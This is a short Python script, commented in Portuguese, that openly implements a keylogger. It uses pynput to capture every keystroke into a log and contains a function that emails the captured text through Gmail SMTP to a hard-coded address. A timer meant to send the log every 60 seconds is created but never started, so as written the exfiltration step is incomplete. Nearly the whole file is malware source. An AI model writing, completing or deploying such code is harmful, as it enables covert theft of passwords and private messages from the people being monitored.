from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#configuração do email
EMAIL_ORIGEM = "yuutapobre742@gmail.com"
EMAIL_DESTINO = "yuutapobre742@gmail.com"
SENHA_EMAIL = "#"

def enviar_email(mensagem):
    msg = MIMEText(mensagem)
    msg['Subject'] = 'Dados Capturados pelo Keylogger'
    msg['From'] = EMAIL_ORIGEM
    msg['To'] = EMAIL_DESTINO

    try:
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print(f"Erro ao enviar email: {e}")
log = ""

#agendar envio do email a cada 60 segundos
timer = Timer(60.0, enviar_email, [log])

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += ' '
        elif key == keyboard.Key.enter:
            log += '\n'
        elif key == keyboard.Key.backspace:
            log+="[<]"
        else:
            pass

#Inciar o keylogger com enviol automatico
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()